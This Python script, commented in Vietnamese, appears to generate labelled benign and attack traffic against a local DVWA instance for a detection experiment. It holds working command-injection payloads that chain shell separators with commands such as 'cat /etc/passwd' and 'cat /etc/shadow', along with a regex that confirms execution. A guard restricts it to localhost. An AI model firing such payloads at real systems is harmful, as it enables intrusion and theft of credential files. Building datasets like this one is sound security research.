"""Sinh traffic that trong lab CACH LY cho Exp.6 (RQ0): gui request binh thuong + request tan cong"""
import argparse
import re
import time
import urllib.parse
from pathlib import Path

import pandas as pd
import requests

ROOT = Path(__file__).resolve().parents[2]
OUT = ROOT / "data/exp6/traffic.csv"

BENIGN = [

    "8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9", "208.67.222.222", "4.2.2.2",
    "64.6.64.6", "77.88.8.8", "114.114.114.114", "198.51.100.7", "203.0.113.5", "203.0.113.42",

    "127.0.0.1", "10.0.0.1", "10.0.0.138", "192.168.1.1", "192.168.1.10", "192.168.0.254",
    "172.16.0.5", "172.31.255.1", "169.254.1.1",

    "127.0.0.1:8080", "192.168.1.10:22", "10.0.0.1:443", "example.com:443",

    "::1", "2001:4860:4860::8888", "2606:4700:4700::1111", "fe80::1",

    "localhost", "google.com", "www.google.com", "github.com", "api.github.com",
    "cloudflare.com", "example.com", "example.org", "mail.example.com", "cdn.jsdelivr.net",
    "registry.npmjs.org", "pypi.org", "ftp.gnu.org", "ns1.example.net", "db-primary.internal",
    "web01", "gateway.local", "router.home", "server-prod-02",
]
PROOF = re.compile(r"uid=\d+\(|root:.*:0:0:|Linux [\w.-]+ \d|/bin/", re.I)

def dvwa_session(base, user, password):
    s = requests.Session()
    r = s.get(f"{base}/login.php", timeout=10)
    tok = re.search(r"user_token'\s+value='([0-9a-f]+)'", r.text)
    d = {"username": user, "password": password, "Login": "Login"}
    if tok:
        d["user_token"] = tok.group(1)
    s.post(f"{base}/login.php", data=d, timeout=10)
    r = s.get(f"{base}/security.php", timeout=10)
    m = re.search(r"user_token'\s+value='([0-9a-f]+)'", r.text)
    sd = {"security": "low", "seclev_submit": "Submit"}
    if m:
        sd["user_token"] = m.group(1)
    s.post(f"{base}/security.php", data=sd, timeout=10)
    s.cookies.set("security", "low")
    return s

CMDS = ["id", "whoami", "uname -a", "cat /etc/passwd", "ls -la /", "echo T05MARKER",
        "cat /etc/hosts", "pwd", "hostname", "cat /etc/shadow"]
SEPS = [";", "|", "||", "&", "\n"]
BUILTIN_ATTACKS = [f"{sep}{c}" for c in CMDS for sep in SEPS]

def get_token(s, base):
    r = s.get(f"{base}/vulnerabilities/exec/", timeout=10)
    m = re.search(r"user_token'\s+value='([0-9a-f]+)'", r.text)
    return m.group(1) if m else None

def send(s, base, val):
    data = {"ip": val, "Submit": "Submit"}
    tk = get_token(s, base)
    if tk:
        data["user_token"] = tk
    r = s.post(f"{base}/vulnerabilities/exec/", data=data, timeout=15)
    return 1 if PROOF.search(r.text) else 0

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:4280")
    ap.add_argument("--attack-file", default=None,
                    help="File payload tan cong (moi dong 1 payload). Bo trong = dung bo co san.")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="password")
    ap.add_argument("--benign-reps", type=int, default=2)
    a = ap.parse_args()
    if not a.base.startswith("http://127.0.0.1") and "localhost" not in a.base:
        raise SystemExit("CHAN AN TOAN: chi cho phep 127.0.0.1/localhost.")
    if a.attack_file:
        attacks = [ln.strip() for ln in Path(a.attack_file).read_text(encoding="utf-8", errors="replace").split("\n") if ln.strip()]
    else:
        attacks = BUILTIN_ATTACKS
    s = dvwa_session(a.base, a.user, a.password)
    rows = []
    for rep in range(a.benign_reps):
        for b in BENIGN:
            ex = send(s, a.base, b)
            rows.append({"payload": urllib.parse.unquote(b), "label": 0, "executed": ex, "app": "dvwa"})
    for atk in attacks:
        val = f"127.0.0.1 {atk}" if not re.match(r"^[;|&]", atk) else f"127.0.0.1{atk}"
        ex = send(s, a.base, val)
        rows.append({"payload": urllib.parse.unquote(val), "label": 1, "executed": ex, "app": "dvwa"})
        time.sleep(0.05)
    df = pd.DataFrame(rows)
    df.insert(0, "payload_id", [f"tr_{i:04d}" for i in range(len(df))])
    OUT.parent.mkdir(parents=True, exist_ok=True)
    df.to_csv(OUT, index=False, encoding="utf-8")
    print(f"Ghi {len(df)} request ({int((df.label==0).sum())} benign, {int((df.label==1).sum())} attack; "
          f"chay duoc {int(df.executed.sum())}) -> {OUT}")

if __name__ == "__main__":
    main()
